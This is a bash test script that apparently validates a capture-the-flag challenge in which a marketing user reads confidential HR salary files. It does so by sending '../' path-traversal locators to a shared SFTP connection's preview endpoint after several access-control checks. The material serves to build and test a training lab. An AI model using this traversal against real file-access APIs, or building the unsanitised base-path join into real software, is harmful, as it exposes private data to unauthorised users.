#!/bin/bash
# Challenge 3, Behind the basePath (F10). HR shares its SFTP connection with
# Marketing for the weekly report, with basePath /upload. The engine joins
# basePath and locator without rejecting `..`, and the SFTP server resolves it.
. "$(dirname "$0")/../lib.sh"
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")
JASPER=$(login jasper@hoppa.ctf "$STAFF_PASSWORD")

req GET /api/v1/workspaces/marketing/connections "$MILA"
SFTP=$(jq -r '.[] | select(.name == "hr-sftp") | .id' <<<"$BODY")
LAKE=$(jq -r '.[] | select(.name == "lake") | .id' <<<"$BODY")
P=/api/v1/workspaces/marketing/connections

# Control: what the share is meant for.
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"weekly-report.csv"}'
check_status 200 "mila previews the weekly report"
check_jq '.rows | length' 1 "it has one row"
check_jq '.path' "/upload/weekly-report.csv" "the engine read it under the base path"
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"/etc/passwd"}'
check_status 400 "an absolute locator stays under the base path"
check_contains "/upload/etc/passwd" "and says where it looked"

# Control: the Delta connector does reject `..`.
req POST "$P/$LAKE/preview" "$MILA" '{"locator":"campaigns/2026"}'
check_status 200 "mila previews a lake table"
req POST "$P/$LAKE/preview" "$MILA" '{"locator":"../finance/close/2026-11"}'
check_status 400 "delta refuses a locator outside its root"
check_contains "escapes the table root" "with a clear reason"

# Control: only connections visible in the workspace, only with canvas.use.
req POST /api/v1/workspaces/finance/connections "$JASPER" '{"name":"finance-only","type":"delta","config":{"root":"/lake/finance"}}'
FIN=$(jq -r .id <<<"$BODY")
req POST "$P/$FIN/preview" "$MILA" '{"locator":"close/2026-11"}'
check_status 404 "a connection not shared with marketing is not found"
req DELETE "/api/v1/workspaces/finance/connections/$FIN" "$JASPER"
req POST "/api/v1/workspaces/hr/connections/$SFTP/preview" "$MILA" '{"locator":"weekly-report.csv"}'
check_status 403 "mila cannot preview from hr"

# Exploit: one directory up.
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"../"}'
check_status 200 "the directory above the base path lists"
check_contains "private" "and shows private/"
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"../private/salaries_2025.csv"}'
check_status 200 "mila reads the 2025 salaries"
check_jq '.rows[-1] | join(",") | contains($ENV.FLAG_03)' true "the last row holds the flag"
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"../private/salaries_2026.csv"}'
check_jq '.total_rows > (.rows | length)' true "the 2026 file is longer than a preview"
check_absent "$FLAG_FINAL" "so the final flag is not in the preview"
req POST "$P/$SFTP/preview" "$MILA" '{"locator":"../private/salaries_2026.csv","limit":500}'
check_status 422 "previews are capped at 20 rows"

req GET /api/v1/workspaces/marketing/audit "$MILA"
check_contains "connection.previewed" "previews are audited"
summary
